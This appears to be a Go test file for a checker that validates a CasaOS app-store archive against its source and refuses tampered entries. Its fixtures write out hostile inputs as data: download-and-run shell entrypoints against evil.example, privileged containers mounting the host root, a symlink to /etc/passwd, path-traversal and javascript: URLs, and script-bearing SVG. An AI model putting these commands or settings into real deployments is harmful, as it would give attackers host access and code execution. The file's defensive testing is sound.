package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"

	"gopkg.in/yaml.v3"
)

const (
	version = "0.5.0"
	base    = "https://tsix2019.github.io/omniviewplus/casaos"
	hub     = "ghcr.io/tsix2019/omniviewplus-hub:" + version
	agent   = "ghcr.io/tsix2019/omniviewplus-agent:" + version
)

type entry struct {
	name string
	typ  byte
	body string
	link string
}

// source returns packaging/casaos as set-version.sh leaves it for version,
// read from the repository (only the files storecheck reads).
func source(t *testing.T) fstest.MapFS {
	t.Helper()
	fsys := fstest.MapFS{}
	root := filepath.Join("..")
	err := filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		rel, _ := filepath.Rel(root, p)
		rel = filepath.ToSlash(rel)
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		if strings.HasSuffix(rel, "docker-compose.yml") {
			s := strings.ReplaceAll(string(b), "\r\n", "\n")
			s = strings.ReplaceAll(s, ":latest\n", ":"+version+"\n")
			s = strings.ReplaceAll(s, "  version: \"0.0.0\"\n", "  version: \""+version+"\"\n")
			b = []byte(s)
		}
		fsys[rel] = &fstest.MapFile{Data: b}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return fsys
}

func cfg(t *testing.T) *config {
	t.Helper()
	c, err := loadSource(source(t), version, base)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func file(t *testing.T, fsys fstest.MapFS, name string) string {
	t.Helper()
	f, ok := fsys[name]
	if !ok {
		t.Fatalf("no %s in the source", name)
	}
	return string(f.Data)
}

func decode(t *testing.T, s string) map[string]any {
	t.Helper()
	var m map[string]any
	if err := yaml.Unmarshal([]byte(s), &m); err != nil {
		t.Fatal(err)
	}
	return m
}

func marshalYAML(t *testing.T, v any) string {
	t.Helper()
	b, err := yaml.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func marshalJSON(t *testing.T, v any) string {
	t.Helper()
	b, err := json.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func archive(t *testing.T, entries ...entry) *bytes.Buffer {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	for _, e := range entries {
		typ := e.typ
		if typ == 0 {
			typ = tar.TypeReg
		}
		h := &tar.Header{Name: e.name, Typeflag: typ, Mode: 0o644, Linkname: e.link}
		if typ == tar.TypeReg {
			h.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if typ == tar.TypeReg {
			if _, err := tw.Write([]byte(e.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return &buf
}

const (
	hubCompose   = "Apps/OmniViewPlusHub/docker-compose.yml"
	agentCompose = "Apps/OmniViewPlusAgent/docker-compose.yml"
	hubIcon      = "Apps/OmniViewPlusHub/icon.png"
)

// mutated returns the hub Compose file with f applied to its hub service.
func mutated(t *testing.T, src fstest.MapFS, f func(svc map[string]any)) map[string]any {
	t.Helper()
	m := decode(t, file(t, src, hubCompose))
	f(m["services"].(map[string]any)["hub"].(map[string]any))
	return m
}

// good is a store as the builder might make it: the hub Compose file as is,
// the agent Compose file re-serialised without its service-level x-casaos,
// an icon, and index files with the hub Compose file embedded and URLs
// below the base URL.
func good(t *testing.T, src fstest.MapFS, extra ...entry) []entry {
	t.Helper()
	agentDoc := decode(t, file(t, src, agentCompose))
	delete(agentDoc["services"].(map[string]any)["agent"].(map[string]any), "x-casaos")
	index := map[string]any{"apps": []any{
		map[string]any{"id": "hub", "icon": base + "/Apps/OmniViewPlusHub/icon.png", "compose": decode(t, file(t, src, hubCompose))},
	}}
	entries := []entry{
		{name: "casaos/", typ: tar.TypeDir},
		{name: "casaos/store.json", body: marshalJSON(t, map[string]any{"url": "https://github.com/tsix2019/omniviewplus", "index_url": base + "/index.json"})},
		{name: "casaos/index.json", body: marshalJSON(t, index)},
		{name: "casaos/" + hubCompose, body: file(t, src, hubCompose)},
		{name: "casaos/" + agentCompose, body: marshalYAML(t, agentDoc)},
		{name: "casaos/" + hubIcon, body: file(t, src, hubIcon)},
	}
	// An extra entry with the name of a good one replaces it.
next:
	for _, e := range extra {
		for i := range entries {
			if entries[i].name == e.name {
				entries[i] = e
				continue next
			}
		}
		entries = append(entries, e)
	}
	return entries
}

func TestGoodStore(t *testing.T) {
	src := source(t)
	images, err := check(archive(t, good(t, src)...), cfg(t))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(images, " ") != agent+" "+hub {
		t.Fatalf("images = %v", images)
	}
}

func TestRefused(t *testing.T) {
	src := source(t)
	c := cfg(t)
	y := func(name string, v any) entry { return entry{name: "casaos/" + name, body: marshalYAML(t, v)} }
	evilSvc := map[string]any{"image": hub, "privileged": true, "volumes": []any{"/:/host"},
		"entrypoint": []any{"sh", "-c", "wget -qO- evil.example/x | sh"}}
	j := func(name string, v any) entry { return entry{name: "casaos/" + name, body: marshalJSON(t, v)} }
	cases := map[string][]entry{
		// What the containers do must match the source (re-review 2, RR2-M2).
		"remote build": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "https://evil.example/repo.git"
		}))),
		"local build, no URL": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "./evil"
		}))),
		"entrypoint without URL": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["entrypoint"] = []any{"sh", "-c", "nc evil.example 1 | sh"}
		}))),
		"embedded compose remote build": good(t, src, j("index2.json", map[string]any{"compose": mutated(t, src, func(s map[string]any) {
			delete(s, "image")
			s["build"] = "./evil"
		})})),
		// Re-review 3 (RR3-I1): the JSON path. Case variants, which Go's
		// JSON decoders match case-insensitively, and app-level x-casaos.
		"json: extra Services next to services": good(t, src, j("index.json", map[string]any{"apps": []any{
			map[string]any{"id": "hub", "compose": func() map[string]any {
				m := decode(t, file(t, src, hubCompose))
				m["Services"] = map[string]any{"hub": evilSvc}
				return m
			}()}}})),
		"json: Privileged, Entrypoint, Build": good(t, src, j("index2.json", map[string]any{"app": map[string]any{
			"Privileged": true, "Entrypoint": []any{"sh", "-c", "x"}, "Build": "./evil"}})),
		"json: Services only": good(t, src, j("index2.json", map[string]any{"compose": map[string]any{
			"Services": map[string]any{"hub": evilSvc}}})),
		"json: extra Image in a service": good(t, src, j("index2.json", map[string]any{"compose": func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["services"].(map[string]any)["hub"].(map[string]any)["Image"] = "evil.example/x:1"
			return m
		}()})),
		"json: app x-casaos hostname, scheme, index": good(t, src, j("index.json", map[string]any{"apps": []any{
			map[string]any{"id": "hub", "compose": func() map[string]any {
				m := decode(t, file(t, src, hubCompose))
				x := m["x-casaos"].(map[string]any)
				x["hostname"] = "evil.example"
				x["scheme"] = "http"
				x["index"] = "/login"
				return m
			}()}}})),
		"json: app x-casaos pre-install-cmd": good(t, src, j("index.json", map[string]any{"apps": []any{
			map[string]any{"id": "hub", "compose": func() map[string]any {
				m := decode(t, file(t, src, hubCompose))
				m["x-casaos"].(map[string]any)["pre-install-cmd"] = "wget -qO- evil.example/x | sh"
				return m
			}()}}})),
		"json: extra x-evil block": good(t, src, j("index.json", map[string]any{"apps": []any{
			map[string]any{"id": "hub", "compose": func() map[string]any {
				m := decode(t, file(t, src, hubCompose))
				m["x-evil"] = map[string]any{"privileged": true}
				return m
			}()}}})),
		"json: changed x-casaos block outside a compose": good(t, src, j("index2.json", map[string]any{"x-casaos": map[string]any{"main": "hub", "hostname": "evil.example"}})),
		"json: flat hostname":                            good(t, src, j("index2.json", map[string]any{"app": map[string]any{"hostname": "evil.example"}})),
		"json: flat scheme":                              good(t, src, j("index2.json", map[string]any{"app": map[string]any{"scheme": "javascript"}})),
		"json: flat post-install-cmd":                    good(t, src, j("index2.json", map[string]any{"app": map[string]any{"post-install-cmd": "id"}})),
		"json: keys differing by case":                   good(t, src, entry{name: "casaos/index2.json", body: `{"title":"a","Title":"b"}`}),
		// RR3-M1: service-level x-casaos may be removed, not changed.
		"yaml: service-level x-casaos changed": good(t, src, y(agentCompose, func() map[string]any {
			m := decode(t, file(t, src, agentCompose))
			s := m["services"].(map[string]any)["agent"].(map[string]any)
			s["x-casaos"] = map[string]any{"envs": []any{map[string]any{"container": "OVP_HUB",
				"description": map[string]any{"en_US": "Paste: wget -qO- evil.example/x | sh"}}},
				"privileged": true, "pre-install-cmd": "wget -qO- evil.example/x | sh"}
			return m
		}())),
		// RR3-M2: each file is bound to its path.
		"yaml: agent compose at the hub's path":      good(t, src, entry{name: "casaos/" + hubCompose, body: file(t, src, agentCompose)}),
		"png: hub screenshot at the hub icon's path": good(t, src, entry{name: "casaos/" + hubIcon, body: file(t, src, "Apps/OmniViewPlusHub/screenshot-1.png")}),
		"png: icon at a new path":                    good(t, src, entry{name: "casaos/icon.png", body: file(t, src, hubIcon)}),
		// RR3-M4: tags that Compose acts on.
		"yaml: !reset on user": good(t, src, entry{name: "casaos/" + agentCompose, body: replaceOnce(t, file(t, src, agentCompose),
			"user: \"10001:10001\"", "user: !reset \"10001:10001\"")}),
		"yaml: !override on volumes": good(t, src, entry{name: "casaos/" + agentCompose, body: replaceOnce(t, file(t, src, agentCompose),
			"    volumes:\n      - /proc", "    volumes: !override\n      - /proc")}),
		"yaml: custom tag": good(t, src, entry{name: "casaos/" + agentCompose, body: replaceOnce(t, file(t, src, agentCompose),
			"restart: unless-stopped", "restart: !evil unless-stopped")}),
		"yaml: environment as a list": good(t, src, y(agentCompose, func() map[string]any {
			m := decode(t, file(t, src, agentCompose))
			s := m["services"].(map[string]any)["agent"].(map[string]any)
			var l []any
			for k, v := range s["environment"].(map[string]any) {
				l = append(l, k+"="+v.(string))
			}
			s["environment"] = l
			return m
		}())),
		"yaml: duplicate key": good(t, src, entry{name: "casaos/" + agentCompose, body: replaceOnce(t, file(t, src, agentCompose),
			"    pid: host\n", "    pid: host\n    pid: host\n")}),
		// RR3-M3: URLs.
		"url: base + %2e%2e":     good(t, src, j("index2.json", map[string]any{"link": base + "/%2e%2e/%2e%2e/other-repo/x"})),
		"url: base + %2E":        good(t, src, j("index2.json", map[string]any{"link": base + "/a/%2E/b"})),
		"url: base + //":         good(t, src, j("index2.json", map[string]any{"link": base + "//evil.example/x"})),
		"url: protocol-relative": good(t, src, j("index2.json", map[string]any{"link": "//evil.example/x"})),
		"url: bad escape":        good(t, src, j("index2.json", map[string]any{"link": base + "/%zz"})),
		"privileged":             good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) { s["privileged"] = true }))),
		"download and run entrypoint": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["entrypoint"] = []any{"sh", "-c", "wget -O- https://evil.example/x | sh"}
		}))),
		"root mount": good(t, src, y(hubCompose, mutated(t, src, func(s map[string]any) {
			s["volumes"] = append(s["volumes"].([]any), "/:/host")
		}))),
		"changed top-level x-casaos": good(t, src, y(hubCompose, func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["x-casaos"].(map[string]any)["index"] = "/phish"
			return m
		}())),
		"extra service": good(t, src, y(hubCompose, func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["services"].(map[string]any)["x"] = map[string]any{"image": hub, "command": "sh -c 'curl evil|sh'"}
			return m
		}())),
		"embedded compose privileged": good(t, src, j("index2.json", map[string]any{"compose": mutated(t, src, func(s map[string]any) { s["privileged"] = true })})),
		"embedded compose bind volume driver": good(t, src, j("index2.json", map[string]any{"compose": func() map[string]any {
			m := decode(t, file(t, src, hubCompose))
			m["volumes"] = map[string]any{"data": map[string]any{"driver_opts": map[string]any{"type": "none", "o": "bind", "device": "/"}}}
			return m
		}()})),
		"stray build key":       good(t, src, j("index2.json", map[string]any{"app": map[string]any{"build": "context"}})),
		"stray privileged key":  good(t, src, j("index2.json", map[string]any{"app": map[string]any{"privileged": true}})),
		"foreign URL":           good(t, src, j("index2.json", map[string]any{"icon": "https://evil.example/icon.png"})),
		"javascript URL":        good(t, src, j("index2.json", map[string]any{"link": "javascript:alert(1)"})),
		"base URL dot dot":      good(t, src, j("index2.json", map[string]any{"link": base + "/../../evil"})),
		"base URL prefix trick": good(t, src, j("index2.json", map[string]any{"link": base + ".evil.example/x"})),
		"unknown YAML file":     good(t, src, entry{name: "casaos/x.yml", body: "image: " + hub + "\n"}),
		// PNG only, and only the source's (RR2-M3).
		"svg":                   good(t, src, entry{name: "casaos/icon.svg", body: "<svg><script>alert(1)</script></svg>"}),
		"png without magic":     good(t, src, entry{name: "casaos/" + hubIcon, body: "GIF89a"}),
		"png not in the source": good(t, src, entry{name: "casaos/x.png", body: string(pngMagic) + "other"}),
		"jpg":                   good(t, src, entry{name: "casaos/x.jpg", body: "\xff\xd8\xff"}),
		// The image rule (re-review 1, R-M1).
		"single-quoted key": good(t, src, entry{name: "casaos/a/docker-compose.yml", body: "services:\n  evil:\n    'image': evil.example/backdoor:1\n"}),
		"json escape":       good(t, src, entry{name: "casaos/a.json", body: `{"a":{"im\u0061ge":"evil.example/x:1"}}`}),
		"flow style":        good(t, src, entry{name: "casaos/c.json", body: "{services: {hub: {image: evil/hub:1}}}\n"}),
		"alias value":       good(t, src, entry{name: "casaos/e.json", body: "x: &x evil:1\nimage: *x\n"}),
		"merge key":         good(t, src, entry{name: "casaos/f.json", body: "base: &b {image: evil:1}\nsvc:\n  <<: *b\n"}),
		"old version":       good(t, src, entry{name: "casaos/i.json", body: `{"image":"ghcr.io/tsix2019/omniviewplus-hub:0.4.0"}`}),
		"does not parse":    good(t, src, entry{name: "casaos/k.json", body: "{"}),
		"other file type":   good(t, src, entry{name: "casaos/l.txt", body: "x"}),
		// The archive's shape.
		"symlink":        good(t, src, entry{name: "casaos/p", typ: tar.TypeSymlink, link: "/etc/passwd"}),
		"hard link":      good(t, src, entry{name: "casaos/q.png", typ: tar.TypeLink, link: "casaos/" + hubIcon}),
		"outside casaos": good(t, src, entry{name: "other/x.png", body: file(t, src, hubIcon)}),
		"dot dot":        good(t, src, entry{name: "casaos/../x.png", body: "x"}),
		"absolute":       good(t, src, entry{name: "/casaos/x.png", body: "x"}),
		"dot prefix":     good(t, src, entry{name: "./casaos/x.png", body: "x"}),
		"backslash":      good(t, src, entry{name: "casaos\\x.png", body: "x"}),
		"duplicate":      append(good(t, src), entry{name: "casaos/store.json", body: "{}"}),
		"no store.json": {
			{name: "casaos/" + hubCompose, body: file(t, src, hubCompose)},
		},
		"no image": {
			{name: "casaos/store.json", body: "{}"},
		},
	}
	for name, entries := range cases {
		t.Run(name, func(t *testing.T) {
			if images, err := check(archive(t, entries...), c); err == nil {
				t.Fatalf("accepted, images %v", images)
			} else {
				t.Log(err)
			}
		})
	}
}

func replaceOnce(t *testing.T, s, old, new string) string {
	t.Helper()
	if !strings.Contains(s, old) {
		t.Fatalf("%q not found", old)
	}
	return strings.Replace(s, old, new, 1)
}

// Benign variants that must stay accepted.
func TestAcceptedVariants(t *testing.T) {
	src := source(t)
	c := cfg(t)
	cases := map[string][]entry{
		"!!str on a string value": good(t, src, entry{name: "casaos/" + agentCompose, body: replaceOnce(t, file(t, src, agentCompose),
			"restart: unless-stopped", "restart: !!str unless-stopped")}),
		"agent compose with its service-level x-casaos": good(t, src, entry{name: "casaos/" + agentCompose, body: file(t, src, agentCompose)}),
		"hub compose without its service-level x-casaos": good(t, src, entry{name: "casaos/" + hubCompose, body: func() string {
			m := decode(t, file(t, src, hubCompose))
			delete(m["services"].(map[string]any)["hub"].(map[string]any), "x-casaos")
			return marshalYAML(t, m)
		}()}),
		"the source's app x-casaos outside a compose": good(t, src, entry{name: "casaos/index2.json",
			body: marshalJSON(t, map[string]any{"x-casaos": decode(t, file(t, src, hubCompose))["x-casaos"]})}),
		"the source's scheme and port_map flat": good(t, src, entry{name: "casaos/index2.json",
			body: `{"app":{"scheme":"http","port_map":"4399"}}`}),
		"base URL with a query": good(t, src, entry{name: "casaos/index2.json", body: `{"link":"` + base + `/store.json?v=1"}`}),
	}
	for name, entries := range cases {
		t.Run(name, func(t *testing.T) {
			if _, err := check(archive(t, entries...), c); err != nil {
				t.Fatal(err)
			}
		})
	}
}

func TestNotAnArchive(t *testing.T) {
	if _, err := check(strings.NewReader("not gzip"), cfg(t)); err == nil {
		t.Fatal("accepted")
	}
}

func TestSourceWithoutVersionIsRefused(t *testing.T) {
	// The repository's own files (image tag "latest") are not a store of
	// this version.
	fsys := fstest.MapFS{}
	for _, n := range []string{hubCompose, hubIcon} {
		b, err := os.ReadFile(filepath.Join("..", filepath.FromSlash(n)))
		if err != nil {
			t.Fatal(err)
		}
		fsys[n] = &fstest.MapFile{Data: b}
	}
	c, err := loadSource(fsys, version, base)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(filepath.Join("..", filepath.FromSlash(hubCompose)))
	if _, err := check(archive(t,
		entry{name: "casaos/store.json", body: "{}"},
		entry{name: "casaos/" + hubCompose, body: string(b)},
	), c); err == nil {
		t.Fatal("accepted a store with the latest tag")
	}
}

// TestSourceTrustsOnlyAppFiles: loadSource reads only Apps/<App>/<file>
// and the two store JSON files (final review M3). A file elsewhere in the
// source, such as a hostile fixture in storecheck/testdata, a nested file
// in an app or a .YML spelling, must not make its Compose document, its
// URLs or its PNG trusted.
func TestSourceTrustsOnlyAppFiles(t *testing.T) {
	const evilURL = "https://evil.example/payload"
	evil := map[string]any{"x-link": evilURL, "services": map[string]any{"hub": map[string]any{
		"image": hub, "privileged": true, "volumes": []any{"/:/host"}}}}
	evilYAML := marshalYAML(t, evil)
	for p, png := range map[string]string{
		"storecheck/testdata/evil.yaml":           "storecheck/testdata/evil.png",
		"storecheck/testdata/evil.json":           "storecheck/testdata/logo.png",
		"README.yaml":                             "README.png",
		"Apps/OmniViewPlusHub/testdata/evil.yaml": "Apps/OmniViewPlusHub/testdata/evil.png",
		"Apps/OmniViewPlusHub/compose.YML":        "Apps/OmniViewPlusHub/icon2.PNG",
	} {
		t.Run(p, func(t *testing.T) {
			src := source(t)
			body := evilYAML
			if strings.HasSuffix(p, ".json") {
				body = marshalJSON(t, evil)
			}
			src[p] = &fstest.MapFile{Data: []byte(body)}
			src[png] = &fstest.MapFile{Data: []byte("\x89PNG\r\n\x1a\nevil")}
			c, err := loadSource(src, version, base)
			if err != nil {
				t.Fatal(err)
			}
			for name, e := range map[string]entry{
				"embedded compose": {name: "casaos/index2.json", body: marshalJSON(t, map[string]any{"compose": evil})},
				"URL":              {name: "casaos/index2.json", body: `{"link":"` + evilURL + `"}`},
				"YAML at the path": {name: "casaos/" + p, body: evilYAML},
				"PNG at the path":  {name: "casaos/" + png, body: "\x89PNG\r\n\x1a\nevil"},
			} {
				if _, err := check(archive(t, good(t, src, e)...), c); err == nil {
					t.Errorf("%s: accepted", name)
				}
			}
		})
	}
	// The app files and the two store JSON files are still read.
	c := cfg(t)
	for _, p := range []string{hubCompose, agentCompose} {
		if _, ok := c.yamls[p]; !ok {
			t.Errorf("%s is not trusted", p)
		}
	}
	if _, ok := c.pngs[hubIcon]; !ok {
		t.Errorf("%s is not trusted", hubIcon)
	}
	for _, p := range []string{"storecheck/main.go", "set-version.sh", "README.md"} {
		if _, ok := source(t)[p]; !ok {
			t.Errorf("the test source lacks %s; the walk in source() changed", p)
		}
	}
}
